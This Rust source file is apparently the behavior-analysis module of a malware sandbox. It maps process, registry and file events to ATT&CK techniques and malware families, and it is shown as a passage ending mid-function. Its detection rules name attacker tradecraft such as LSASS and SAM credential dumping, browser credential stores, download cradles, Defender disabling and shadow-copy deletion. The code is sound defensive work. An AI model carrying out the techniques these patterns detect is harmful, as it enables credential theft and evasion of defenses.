//! Observed behavior mapped to ATT&CK, never a verdict.
//!
//! The rules read only data the report already carries. A rule fires only when
//! the evidence line is direct (a Run key was set, a service was created, a
//! shell was started by an Office image); a generic connection or DNS lookup is
//! left in its evidence section instead of being dressed as a technique. The
//! section is an observation list with a technique for orientation, not a
//! malware score.

use std::collections::{HashMap, HashSet};

use serde::{Deserialize, Serialize};

use super::{SandboxConnection, SandboxEtwEvent, SandboxFileEvent, SandboxProcess};

/// One observed behavior. `technique` is the ATT&CK ID it maps to; `detail` is
/// the evidence that made the rule fire.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BehaviorFinding {
    pub technique: String,
    pub title: String,
    pub detail: String,
}

/// A malware family whose techniques appeared together in one run. This is
/// observed compatibility for orientation, not a malware verdict.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MalwareKind {
    pub kind: &'static str,
    pub techniques: Vec<String>,
}

/// Derive the malware families a run is compatible with from its observed
/// techniques. A single network connection or a lone download is not enough:
/// each family below needs the combination described in its guard.
pub fn malware_kinds<'a>(techniques: impl IntoIterator<Item = &'a str>) -> Vec<MalwareKind> {
    let techniques: Vec<&str> = techniques.into_iter().collect();
    let has = |prefix: &str| {
        techniques
            .iter()
            .any(|technique| technique.starts_with(prefix))
    };
    let mut kinds = Vec::new();

    if has("T1486") || has("T1490") {
        push_kind(&mut kinds, &techniques, "ransomware", &["T1486", "T1490"]);
    }
    if has("T1003") || has("T1555") || has("T1552") || has("T1539") {
        push_kind(
            &mut kinds,
            &techniques,
            "stealer",
            &["T1003", "T1555", "T1552", "T1539"],
        );
    }
    let loader_transfer = has("T1105") || has("T1574");
    let loader_exec = has("T1059") || has("T1218") || has("T1204");
    if loader_transfer && loader_exec {
        push_kind(
            &mut kinds,
            &techniques,
            "loader",
            &["T1105", "T1574", "T1059", "T1218", "T1204"],
        );
    }
    let worm_discovery = has("T1046") || has("T1210");
    let worm_lateral = has("T1021") || has("T1570");
    if worm_discovery && worm_lateral {
        push_kind(
            &mut kinds,
            &techniques,
            "worm",
            &["T1046", "T1210", "T1021", "T1570"],
        );
    }
    let backdoor_network = has("T1071") || has("T1095") || has("T1571");
    let backdoor_persistence = has("T1547") || has("T1543") || has("T1053");
    if backdoor_network && backdoor_persistence {
        push_kind(
            &mut kinds,
            &techniques,
            "backdoor",
            &["T1071", "T1095", "T1571", "T1547", "T1543", "T1053"],
        );
    }
    if has("T1485") || has("T1561") {
        push_kind(&mut kinds, &techniques, "wiper", &["T1485", "T1561"]);
    }

    kinds
}

fn push_kind(
    kinds: &mut Vec<MalwareKind>,
    techniques: &[&str],
    kind: &'static str,
    prefixes: &[&str],
) {
    let mut evidence = Vec::new();
    for technique in techniques {
        if prefixes.iter().any(|prefix| technique.starts_with(prefix)) {
            let technique = (*technique).to_string();
            if !evidence.contains(&technique) {
                evidence.push(technique);
            }
        }
    }
    if !evidence.is_empty() {
        kinds.push(MalwareKind {
            kind,
            techniques: evidence,
        });
    }
}

const MAX_FINDINGS: usize = 50;
pub(super) const MAX_PER_TECHNIQUE: usize = 10;

/// Network evidence needed by the two network rules. A separate value keeps the
/// analysis entry point within the argument limit and makes the optional DNS
/// telemetry explicit.
pub(super) struct NetworkEvidence<'a> {
    connections: &'a [SandboxConnection],
    dns_telemetry: bool,
}

impl<'a> NetworkEvidence<'a> {
    pub(super) fn new(connections: &'a [SandboxConnection], dns_telemetry: bool) -> Self {
        Self {
            connections,
            dns_telemetry,
        }
    }
}

/// Compute the observed behavior from the report's evidence, without network
/// telemetry. Tests use this entry point; production calls the full one.
#[cfg(test)]
pub(super) fn analyze(
    processes: &[SandboxProcess],
    sample_pid: Option<u32>,
    etw_events: &[SandboxEtwEvent],
    registry_changed: &[String],
    persistence: &[String],
    file_events: &[SandboxFileEvent],
) -> Vec<BehaviorFinding> {
    analyze_with_connections(
        processes,
        sample_pid,
        etw_events,
        registry_changed,
        persistence,
        file_events,
        &[],
        &[],
        NetworkEvidence::new(&[], false),
    )
}

/// Compute the observed behavior from the report's evidence, including the
/// network rules when DNS telemetry was active.
#[allow(clippy::too_many_arguments)]
pub(super) fn analyze_with_connections(
    processes: &[SandboxProcess],
    sample_pid: Option<u32>,
    etw_events: &[SandboxEtwEvent],
    registry_changed: &[String],
    persistence: &[String],
    file_events: &[SandboxFileEvent],
    streams: &[String],
    reparse: &[String],
    network: NetworkEvidence<'_>,
) -> Vec<BehaviorFinding> {
    let mut findings = Vec::new();
    let mut seen = HashSet::new();
    // Short-lived children (sc.exe, reg.exe) can be missing from the polled
    // process list while their trace still starts them under the sample; the
    // event's own process-start is attribution enough. An empty list keeps the
    // permissive behavior above instead of filtering everything out.
    let mut scope = process_scope(processes, sample_pid);
    if !scope.is_empty() {
        scope.extend(
            etw_events
                .iter()
                .filter(|event| event.kind == "process-start")
                .filter_map(|event| event.pid),
        );
    }

    ransomware(&mut findings, &mut seen, file_events);
    run_keys(
        &mut findings,
        &mut seen,
        etw_events,
        registry_changed,
        &scope,
    );
    persistence_entries(&mut findings, &mut seen, persistence);
    persistence_keys(
        &mut findings,
        &mut seen,
        etw_events,
        registry_changed,
        &scope,
    );
    unmapped_registry_sets(&mut findings, &mut seen, etw_events, &scope);
    startup_folder(&mut findings, &mut seen, etw_events, file_events, &scope);
    office_children(&mut findings, &mut seen, processes, &scope);
    encoded_powershell(&mut findings, &mut seen, processes, &scope);
    command_lines(&mut findings, &mut seen, processes, &scope);
    masquerading(&mut findings, &mut seen, etw_events, &scope);
    network_behavior(
        &mut findings,
        &mut seen,
        network.connections,
        etw_events,
        &scope,
        network.dns_telemetry,
    );
    service_scanning(&mut findings, &mut seen, network.connections, &scope);
    dropped_executables(&mut findings, &mut seen, etw_events, &scope);
    dropped_drivers(&mut findings, &mut seen, etw_events, &scope);
    driver_loads(&mut findings, &mut seen, etw_events, &scope);
    file_metadata(&mut findings, &mut seen, streams, reparse);
    image_loads(&mut findings, &mut seen, etw_events, &scope);

    findings
}

/// An ETW event belongs to the sample when its PID is in the sample tree. An
/// empty scope means the report had no process list at all; keep the event
/// rather than silently dropping all evidence. Snapshot events without a PID
/// are handled by the rule that reads them.
fn event_in_scope(event: &SandboxEtwEvent, scope: &HashSet<u32>) -> bool {
    if scope.is_empty() {
        return true;
    }
    event.pid.is_none_or(|pid| scope.contains(&pid))
}

/// The sample tree, used for the process-based rules: a process started during
/// the run but outside the sample's lineage is not the sample's behavior.
fn process_scope(processes: &[SandboxProcess], sample_pid: Option<u32>) -> HashSet<u32> {
    let Some(root) = sample_pid else {
        return processes.iter().map(|process| process.pid).collect();
    };

    let mut scope = HashSet::from([root]);
    let mut changed = true;
    while changed {
        changed = false;
        for process in processes {
            if !scope.contains(&process.pid) && scope.contains(&process.parent) {
                scope.insert(process.pid);
                changed = true;
            }
        }
    }
    scope
}

fn run_keys(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    registry_changed: &[String],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope)
            || !matches!(event.kind.as_str(), "registry-set" | "registry-create")
        {
            continue;
        }
        if !is_run_key(&event.detail) {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        push_with_key(
            findings,
            seen,
            "T1547.001",
            "Run/RunOnce registry key",
            format!("{}{pid}", event.detail),
            source_key(&event.detail),
        );
    }
    for change in registry_changed {
        if is_run_key(change) {
            push_with_key(
                findings,
                seen,
                "T1547.001",
                "Run/RunOnce registry key",
                format!("{change} (snapshot)"),
                source_key(change),
            );
        }
    }
}

fn persistence_entries(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    persistence: &[String],
) {
    for entry in persistence {
        let mapping = if entry.starts_with("service: ") {
            Some(("T1543.003", "Windows service"))
        } else if entry.starts_with("task: ") {
            Some(("T1053.005", "Scheduled task"))
        } else if entry.starts_with("wmi: ") {
            Some(("T1546.003", "WMI event subscription"))
        } else {
            None
        };
        if let Some((technique, title)) = mapping {
            push(findings, seen, technique, title, entry.clone());
        }
    }
}

fn persistence_keys(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    registry_changed: &[String],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope)
            || !matches!(event.kind.as_str(), "registry-set" | "registry-create")
        {
            continue;
        }
        let Some((technique, title)) = classify_persistence_key(&event.detail) else {
            continue;
        };
        let detail = event.detail.trim_end_matches('\\');
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        let detail = format!("{detail}{pid}");
        let key = persistence_key(technique, &detail);
        push_with_key(findings, seen, technique, title, detail, key);
    }
    for change in registry_changed {
        if let Some((technique, title)) = classify_persistence_key(change) {
            let detail = format!("{change} (snapshot)");
            let key = persistence_key(technique, &detail);
            push_with_key(findings, seen, technique, title, detail, key);
        }
    }
}

/// A SetValueKey whose key handle was opened before the trace started arrives
/// with only a value name. `AppInit_DLLs` is distinctive enough to name the
/// technique; other values wait for a resolvable key.
fn unmapped_registry_sets(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope)
            || event.kind != "registry-set-unmapped"
            || !event.detail.eq_ignore_ascii_case("AppInit_DLLs")
        {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        push(
            findings,
            seen,
            "T1546.010",
            "AppInit DLL persistence",
            format!("AppInit_DLLs (unresolved key){pid}"),
        );
    }
}

fn classify_persistence_key(detail: &str) -> Option<(&'static str, &'static str)> {
    let lower = detail.to_ascii_lowercase();
    let winlogon = [
        "\\winlogon\\userinit",
        "\\winlogon\\shell",
        "\\winlogon\\taskman",
        "\\winlogon\\appsetup",
    ]
    .iter()
    .any(|key| has_key_path(&lower, key));
    if winlogon {
        return Some(("T1547.004", "Winlogon Userinit/Shell"));
    }
    if lower.contains("\\image file execution options\\") && has_key_path(&lower, "\\debugger") {
        return Some(("T1546.012", "Image File Execution Options debugger"));
    }
    if lower.contains("\\clsid\\") && has_key_path(&lower, "\\inprocserver32") {
        return Some(("T1546.015", "COM InprocServer32 hijack"));
    }
    if lower.contains("\\microsoft\\windows nt\\")
        && has_key_path(&lower, "\\currentversion\\windows\\appinit_dlls")
    {
        return Some(("T1546.010", "AppInit DLL persistence"));
    }
    if lower.contains("\\currentversion\\windows\\")
        && ["\\windows\\load", "\\windows\\run"]
            .iter()
            .any(|key| has_key_path(&lower, key))
    {
        return Some(("T1547.001", "Windows Load/Run value"));
    }
    if has_key_path(&lower, "\\microsoft\\netsh") {
        return Some(("T1546.007", "Netsh helper DLL"));
    }
    if has_key_path(&lower, "\\control\\lsa\\security packages")
        || has_key_path(&lower, "\\control\\lsa\\authentication packages")
    {
        return Some(("T1547.005", "Security Support Provider"));
    }
    if lower.contains("\\system\\currentcontrolset\\services\\")
        || lower.contains("\\system\\controlset001\\services\\")
    {
        // The sandbox's own service and driver are harness, not sample
        // behavior; the box creates/updates them around every run.
        if lower.contains("\\services\\sbiesvc") || lower.contains("\\services\\sbiedrv") {
            return None;
        }
        // A service key alone is weak: Sandboxie materializes host service keys
        // in the box hive on first access. The values that point Windows at the
        // binary are what an install writes.
        if !is_service_config_value(detail) {
            return None;
        }
        return Some(("T1543.003", "Windows service or driver key"));
    }
    let defender_exclusion = lower.contains("\\windows defender\\exclusions\\")
        && ["\\paths", "\\processes", "\\extensions", "\\ipaddresses"]
            .iter()
            .any(|suffix| lower.contains(suffix));
    if defender_exclusion {
        return Some(("T1562.001", "Defender exclusion key"));
    }
    let defender = lower.contains("\\windows defender")
        && [
            "\\disableantispyware",
            "\\disablerealtimemonitoring",
            "\\disablebehaviormonitoring",
            "\\disableioavprotection",
            "\\disablescriptscanning",
        ]
        .iter()
        .any(|value| has_key_path(&lower, value));
    if defender {
        return Some(("T1562.001", "Defender disable key"));
    }
    None
}

fn startup_folder(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    file_events: &[SandboxFileEvent],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope)
            || event.kind != "file-create"
            || !is_startup_path(&event.detail)
            || !has_startup_extension(&event.detail)
        {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        push(
            findings,
            seen,
            "T1547.001",
            "Startup folder persistence",
            format!("{}{pid}", event.detail),
        );
    }
    for file in file_events {
        if !file.created
            || file.cache
            || !is_startup_path(&file.path)
            || !has_startup_extension(&file.path)
        {
            continue;
        }
        push(
            findings,
            seen,
            "T1547.001",
            "Startup folder persistence",
            format!("{} (snapshot)", file.path),
        );
    }
}

fn is_startup_path(path: &str) -> bool {
    path.to_ascii_lowercase()
        .contains("\\start menu\\programs\\startup\\")
}

fn has_startup_extension(path: &str) -> bool {
    if has_executable_extension(path) {
        return true;
    }
    std::path::Path::new(path)
        .extension()
        .and_then(|extension| extension.to_str())
        .is_some_and(|extension| extension.eq_ignore_ascii_case("url"))
}

/// A registry key path matches only at a path boundary, so `Winlogon\Shell`
/// does not match `Winlogon\ShellExtension`.
fn has_key_path(detail: &str, key: &str) -> bool {
    detail.match_indices(key).any(|(index, _)| {
        let rest = &detail[index + key.len()..];
        rest.is_empty() || rest.starts_with('\\') || rest.starts_with(' ') || rest.starts_with('=')
    })
}

/// A command line has a remote UNC path when `\\` is not a local device or
/// long-path prefix. `\\?\UNC\` is a real remote share.
fn has_unc_path(command: &str) -> bool {
    command.match_indices("\\\\").any(|(index, _)| {
        let rest = &command[index..];
        if rest.starts_with("\\\\?\\UNC\\") {
            return true;
        }
        !rest.starts_with("\\\\?\\") && !rest.starts_with("\\\\.\\")
    })
}

/// A file path in a command line ends at a delimiter, so `\config\system` does
/// not match `\config\systemprofile`.
fn command_mentions_path(command: &str, path: &str) -> bool {
    command.match_indices(path).any(|(index, _)| {
        let rest = &command[index + path.len()..];
        rest.is_empty() || rest.starts_with([' ', '"', '\'', '/', '\\', '=', ',', ';'])
    })
}

fn office_children(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    processes: &[SandboxProcess],
    scope: &HashSet<u32>,
) {
    let by_pid: HashMap<u32, &SandboxProcess> = processes.iter().map(|p| (p.pid, p)).collect();
    for child in processes {
        if !scope.contains(&child.pid) {
            continue;
        }
        let child_name = child.name.as_deref().unwrap_or("").to_ascii_lowercase();
        if !is_shell(&child_name) {
            continue;
        }
        let Some(parent) = by_pid.get(&child.parent) else {
            continue;
        };
        if !scope.contains(&parent.pid) {
            continue;
        }
        let parent_name = parent.name.as_deref().unwrap_or("").to_ascii_lowercase();
        if !is_office(&parent_name) {
            continue;
        }
        push(
            findings,
            seen,
            "T1204.002",
            "Office application spawned a shell",
            format!("{parent_name} -> {child_name} (pid {})", child.pid),
        );
    }
}

fn encoded_powershell(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    processes: &[SandboxProcess],
    scope: &HashSet<u32>,
) {
    for process in processes {
        if !scope.contains(&process.pid) {
            continue;
        }
        let name = process.name.as_deref().unwrap_or("").to_ascii_lowercase();
        if !is_powershell(&name) {
            continue;
        }
        let command = process.command.as_deref().unwrap_or("");
        if !command.to_ascii_lowercase().contains("-enc") {
            continue;
        }
        push(
            findings,
            seen,
            "T1059.001",
            "PowerShell with an encoded command",
            format!("{} (pid {})", snippet(command, 160), process.pid),
        );
    }
}

fn command_lines(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    processes: &[SandboxProcess],
    scope: &HashSet<u32>,
) {
    for process in processes {
        if !scope.contains(&process.pid) {
            continue;
        }
        let name = process.name.as_deref().unwrap_or("").to_ascii_lowercase();
        let command = process.command.as_deref().unwrap_or("");
        let lower = command.to_ascii_lowercase();
        if lower.is_empty() {
            continue;
        }
        let detail = format!("{} (pid {})", snippet(command, 160), process.pid);

        // Proxy execution: a signed Windows binary starts attacker content.
        if name == "mshta.exe"
            && (lower.contains("http://")
                || lower.contains("https://")
                || lower.contains("javascript:")
                || lower.contains("vbscript:"))
        {
            push(
                findings,
                seen,
                "T1218.005",
                "Mshta proxy execution",
                detail.clone(),
            );
        }
        if name == "regsvr32.exe"
            && (lower.contains("/i:http")
                || lower.contains("/i:\"http")
                || lower.contains("scrobj.dll"))
        {
            push(
                findings,
                seen,
                "T1218.010",
                "Regsvr32 proxy execution",
                detail.clone(),
            );
        }
        if name == "rundll32.exe" && lower.contains("javascript:") {
            push(
                findings,
                seen,
                "T1218.011",
                "Rundll32 proxy execution",
                detail.clone(),
            );
        }
        if name == "rundll32.exe" && is_user_writable_path(&lower) {
            push(
                findings,
                seen,
                "T1218.011",
                "Rundll32 proxy execution",
                detail.clone(),
            );
        }
        if name == "sc.exe"
            && lower.split_whitespace().any(|word| {
                word.eq_ignore_ascii_case("create") || word.eq_ignore_ascii_case("config")
            })
        {
            push(
                findings,
                seen,
                "T1543.003",
                "Windows service",
                detail.clone(),
            );
        }
        // Proxy execution through installers and the .NET registration tools.
        // The signed binary is only evidence when it runs user-supplied content
        // or a remote package; the system locations are normal admin traffic.
        if name == "msiexec.exe" && (has_url(&lower) || is_user_writable_path(&lower)) {
            push(
                findings,
                seen,
                "T1218.007",
                "Msiexec proxy execution",
                detail.clone(),
            );
        }
        if name == "installutil.exe" && is_user_writable_path(&lower) {
            push(
                findings,
                seen,
                "T1218.004",
                "InstallUtil proxy execution",
                detail.clone(),
            );
        }
        if (name == "regasm.exe" || name == "regsvcs.exe") && is_user_writable_path(&lower) {
            push(
                findings,
                seen,
                "T1218.009",
                "Regasm/Regsvcs proxy execution",
                detail.clone(),
            );
        }
        if name == "cmstp.exe"
            && (has_switch(&lower, "s") || has_switch(&lower, "ni"))
            && (is_user_writable_path(&lower) || has_url(&lower))
        {
            push(
                findings,
                seen,
                "T1218.003",
                "CMSTP proxy execution",
                detail.clone(),
            );
        }
        if name == "odbcconf.exe"
            && has_switch(&lower, "a")
            && (is_user_writable_path(&lower) || lower.contains("regsvr"))
        {
            push(
                findings,
                seen,
                "T1218.008",
                "Odbcconf proxy execution",
                detail.clone(),
            );
        }
        if name == "mmc.exe" && is_user_writable_path(&lower) && lower.contains(".msc") {
            push(
                findings,
                seen,
                "T1218.012",
                "MMC proxy execution",
                detail.clone(),
            );
        }
        if name == "msbuild.exe" && is_user_writable_path(&lower) {
            push(
                findings,
                seen,
                "T1127.001",
                "MSBuild proxy execution",
                detail.clone(),
            );
        }
        if (name == "wscript.exe" || name == "cscript.exe") && is_user_writable_path(&lower) {
            push(
                findings,
                seen,
                "T1059.005",
                "Windows Script Host script",
                detail.clone(),
            );
        }

        // Ingress tool transfer and BITS jobs.
        let certutil_download = name == "certutil.exe"
            && (has_switch(&lower, "urlcache") || has_switch(&lower, "verifyctl"))
            && has_url(&lower);
        let downloads = certutil_download
            || (name == "bitsadmin.exe" && has_switch(&lower, "transfer"))
            || ((name == "curl.exe" || name == "wget.exe") && has_url(&lower))
            || (is_powershell(&name)
                && (has_powershell_alias(&lower, "iwr")
                    || has_powershell_alias(&lower, "irm")
                    || has_powershell_alias(&lower, "curl")
                    || has_powershell_alias(&lower, "wget")
                    || [
                        "downloadstring",
                        "downloadfile",
                        "invoke-webrequest",
                        "invoke-restmethod",
                        "net.webclient",
                        "start-bitstransfer",
                    ]
                    .iter()
                    .any(|needle| lower.contains(needle))));
        if downloads {
            push(
                findings,
                seen,
                "T1105",
                "Ingress tool transfer",
                detail.clone(),
            );
        }
        if name == "certutil.exe" && (has_switch(&lower, "decode") || has_switch(&lower, "encode"))
        {
            push(
                findings,
                seen,
                "T1140",
                "Deobfuscate or decode",
                detail.clone(),
            );
        }
        if name == "bitsadmin.exe"
            && (has_switch(&lower, "create") || has_switch(&lower, "addfile"))
        {
            push(findings, seen, "T1197", "BITS job", detail.clone());
        }
        if name == "wmic.exe" && lower.contains("process call create") {
            push(
                findings,
                seen,
                "T1047",
                "WMI process creation",
                detail.clone(),
            );
        }

        // Credential access.
        let lsass_dump = ((name == "procdump.exe" || name == "procdump64.exe")
            && lower.contains("lsass"))
            || (name == "rundll32.exe"
                && lower.contains("comsvcs.dll")
                && lower.contains("minidump"))
            || name == "mimikatz.exe"
            || lower.contains("sekurlsa");
        if lsass_dump {
            push(
                findings,
                seen,
                "T1003.001",
                "LSASS memory credential dump",
                detail.clone(),
            );
        }
        if name == "reg.exe" && reg_save_hive(&lower) {
            push(
                findings,
                seen,
                "T1003.002",
                "SAM or registry hive dump",
                detail.clone(),
            );
        }
        if name == "ntdsutil.exe" && (lower.contains("ifm") || lower.contains("create full")) {
            push(
                findings,
                seen,
                "T1003.003",
                "NTDS credential dump",
                detail.clone(),
            );
        }
        let browser_store = [
            "\\google\\chrome\\user data\\",
            "\\google\\chrome beta\\user data\\",
            "\\google\\chrome dev\\user data\\",
            "\\chromium\\user data\\",
            "\\microsoft\\edge\\user data\\",
            "\\microsoft\\edge beta\\user data\\",
            "\\microsoft\\edge dev\\user data\\",
            "\\bravesoftware\\brave-browser\\user data\\",
            "\\mozilla\\firefox\\profiles\\",
            "\\opera software\\",
            "\\vivaldi\\user data\\",
        ]
        .iter()
        .any(|path| lower.contains(path));
        let browser_artifact = [
            "login data",
            "cookies",
            "web data",
            "local state",
            "logins.json",
            "key3.db",
            "key4.db",
            "places.sqlite",
        ]
        .iter()
        .any(|name| lower.contains(name));
        if browser_store && browser_artifact {
            push(
                findings,
                seen,
                "T1555.003",
                "Browser credential store",
                detail.clone(),
            );
        }
        if name == "vaultcmd.exe" && (lower.contains("/list") || lower.contains("/listcreds")) {
            push(
                findings,
                seen,
                "T1555.004",
                "Credential Manager enumeration",
                detail.clone(),
            );
        }
        if command_mentions_path(&lower, "\\ntds\\ntds.dit") {
            push(
                findings,
                seen,
                "T1003.003",
                "NTDS credential dump",
                detail.clone(),
            );
        } else if command_mentions_path(&lower, "\\config\\sam")
            || command_mentions_path(&lower, "\\config\\security")
            || command_mentions_path(&lower, "\\config\\system")
        {
            push(
                findings,
                seen,
                "T1003.002",
                "SAM or registry hive dump",
                detail.clone(),
            );
        }

        // Discovery: the commands a sample runs to size up the host.
        if name == "whoami.exe" {
            push(
                findings,
                seen,
                "T1033",
                "Current user discovery",
                detail.clone(),
            );
        }
        if name == "net.exe" || name == "net1.exe" {
            if lower
                .split_whitespace()
                .any(|word| matches!(word, "user" | "group" | "localgroup"))
            {
                push(findings, seen, "T1087", "Account discovery", detail.clone());
            }
            if lower
                .split_whitespace()
                .any(|word| word.eq_ignore_ascii_case("view"))
            {
                push(
                    findings,
                    seen,
                    "T1018",
                    "Remote system discovery",
                    detail.clone(),
                );
            }
            if lower.contains(" use ") && has_unc_path(&lower) {
                push(
                    findings,
                    seen,
                    "T1021.002",
                    "Remote SMB execution",
                    detail.clone(),
                );
            }
        }
        if name == "nltest.exe" {
            let trusts = ["/domain_trusts", "/trusted_domains", "/all_trusts"]
                .iter()
                .any(|flag| lower.contains(flag));
            if trusts {
                push(
                    findings,
                    seen,
                    "T1482",
                    "Domain trust discovery",
                    detail.clone(),
                );
            } else if ["/dclist", "/dsgetdc"]
                .iter()
                .any(|flag| lower.contains(flag))
            {
                push(
                    findings,
                    seen,
                    "T1018",
                    "Remote system discovery",
                    detail.clone(),
                );
            }
        }
        if name == "systeminfo.exe" {
            push(
                findings,
                seen,
                "T1082",
                "System information discovery",
                detail.clone(),
            );
        }
        if name == "tasklist.exe" {
            push(findings, seen, "T1057", "Process discovery", detail.clone());
        }
        if name == "netstat.exe" {
            push(
                findings,
                seen,
                "T1049",
                "Network connection discovery",
                detail.clone(),
            );
        }
        if name == "ipconfig.exe" || (name == "arp.exe" && lower.contains("-a")) {
            push(
                findings,
                seen,
                "T1016",
                "Network configuration discovery",
                detail.clone(),
            );
        }

        // Lateral movement: remote sessions, shares and service control.
        if name == "mstsc.exe" && lower.contains("/v:") {
            push(
                findings,
                seen,
                "T1021.001",
                "Remote Desktop session",
                detail.clone(),
            );
        }
        if name == "winrs.exe" && lower.contains("-r:") {
            push(
                findings,
                seen,
                "T1021.006",
                "WinRM remote execution",
                detail.clone(),
            );
        }
        if (name == "psexec.exe" || name == "psexec64.exe") && has_unc_path(&lower) {
            push(
                findings,
                seen,
                "T1021.002",
                "PsExec remote execution",
                detail.clone(),
            );
        }
        if name == "sc.exe" && has_unc_path(&lower) {
            push(
                findings,
                seen,
                "T1021.002",
                "Remote service control",
                detail.clone(),
            );
        }
        if name == "schtasks.exe" && lower.contains("/s ") {
            push(
                findings,
                seen,
                "T1053.005",
                "Remote scheduled task",
                detail.clone(),
            );
        }
        let unc_copy = (name == "xcopy.exe" || name == "robocopy.exe") && has_unc_path(&lower)
            || (name == "cmd.exe" && lower.contains(" copy ") && has_unc_path(&lower))
            || (is_powershell(&name) && lower.contains("copy-item") && has_unc_path(&lower));
        if unc_copy {
            push(
                findings,
                seen,
                "T1570",
                "Lateral tool transfer",
                detail.clone(),
            );
        }

        // Defense evasion.
        let exclusion = is_powershell(&name)
            && (lower.contains("add-mppreference") || lower.contains("set-mppreference"))
            && (lower.contains("exclusionprocess")
                || lower.contains("exclusionextension")
                || lower.contains("exclusionipaddress")
                || (lower.contains("exclusionpath")
                    && (is_user_writable_path(&lower)
                        || [
                            "env:temp",
                            "env:appdata",
                            "env:localappdata",
                            "env:userprofile",
                            "%temp%",
                            "%appdata%",
                            "%localappdata%",
                            "%userprofile%",
                        ]
                        .iter()
                        .any(|variable| lower.contains(variable)))));
        if exclusion {
            push(
                findings,
                seen,
                "T1562.001",
                "Defender exclusion",
                detail.clone(),
            );
        }
        let defense_evasion = lower.contains("amsiutils")
            || lower.contains("amsiinitfailed")
            || (lower.contains("set-mppreference")
                && [
                    "disablerealtimemonitoring",
                    "disableioavprotection",
                    "disablescriptscanning",
                    "disablebehaviormonitoring",
                ]
                .iter()
                .any(|setting| lower.contains(setting)))
            || (name == "sc.exe"
                && lower.contains("windefend")
                && (lower.contains(" stop") || lower.contains(" config")))
            || lower.contains("disableantispyware");
        if defense_evasion {
            push(
                findings,
                seen,
                "T1562.001",
                "Impair defenses",
                detail.clone(),
            );
        }
        if name == "netsh.exe"
            && (lower.contains("advfirewall") || lower.contains("firewall"))
            && (lower.contains("state off") || lower.contains("opmode disable"))
        {
            push(
                findings,
                seen,
                "T1562.004",
                "Firewall disabled",
                detail.clone(),
            );
        }
        if name == "auditpol.exe" && lower.contains("/clear") {
            push(
                findings,
                seen,
                "T1562.002",
                "Event logging disabled",
                detail.clone(),
            );
        }
        if name == "wevtutil.exe"
            && (lower.contains(" sl ") || lower.contains("set-log"))
            && lower.contains("/e:false")
        {
            push(
                findings,
                seen,
                "T1562.002",
                "Event logging disabled",
                detail.clone(),
            );
        }
        if name == "net.exe" && lower.contains("stop") && lower.contains("windefend") {
            push(
                findings,
                seen,
                "T1562.001",
                "Impair defenses",
                detail.clone(),
            );
        }

        // Recovery inhibition and log clearing.
        let recovery_inhibition =
            (name == "vssadmin.exe" && lower.contains("delete") && lower.contains("shadows"))
                || (name == "wmic.exe" && lower.contains("shadowcopy") && lower.contains("delete"))
                || (name == "wbadmin.exe"
                    && lower.contains("delete")
                    && (lower.contains("catalog") || lower.contains("systemstatebackup")))
                || (name == "bcdedit.exe" && lower.contains("recoveryenabled no"));
        if recovery_inhibition {
            push(
                findings,
                seen,
                "T1490",
                "Inhibit system recovery",
                detail.clone(),
            );
        }
        if (name == "wevtutil.exe" && lower.contains(" cl"))
            || (is_powershell(&name) && lower.contains("clear-eventlog"))
        {
            push(
                findings,
                seen,
                "T1070.001",
                "Clear Windows event logs",
                detail,
            );
        }
    }
}

fn is_powershell(name: &str) -> bool {
    name == "powershell.exe" || name == "pwsh.exe"
}

/// Core Windows process names belong in the system directories. A copy running
/// from a user folder is matching a legitimate name from the wrong location.
fn masquerading(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    const SYSTEM_IMAGES: &[&str] = &[
        "svchost.exe",
        "lsass.exe",
        "csrss.exe",
        "services.exe",
        "winlogon.exe",
        "smss.exe",
        "wininit.exe",
        "spoolsv.exe",
        "conhost.exe",
    ];
    for event in etw_events {
        if !event_in_scope(event, scope) || event.kind != "process-start" {
            continue;
        }
        let path = event.detail.trim_matches('"');
        let name = std::path::Path::new(path)
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        if !SYSTEM_IMAGES.contains(&name.as_str()) {
            continue;
        }
        let lower = path.to_ascii_lowercase();
        if lower.contains(r"\windows\system32\")
            || lower.contains(r"\windows\syswow64\")
            || lower.contains(r"\windows\winsxs\")
        {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        push(
            findings,
            seen,
            "T1036.005",
            "Masquerading system binary",
            format!("{path}{pid}"),
        );
    }
}

fn has_switch(command: &str, name: &str) -> bool {
    command.contains(&format!("-{name}")) || command.contains(&format!("/{name}"))
}

fn has_url(command: &str) -> bool {
    ["http://", "https://", "ftp://"]
        .iter()
        .any(|scheme| command.contains(scheme))
}

/// A PowerShell alias only counts when it starts a command segment, so a word
/// like `firmware` or a quoted string is not a download. The inline script after
/// `-Command`/`-c` is what runs, so the search starts there.
fn has_powershell_alias(command: &str, alias: &str) -> bool {
    let script = command
        .find("-command ")
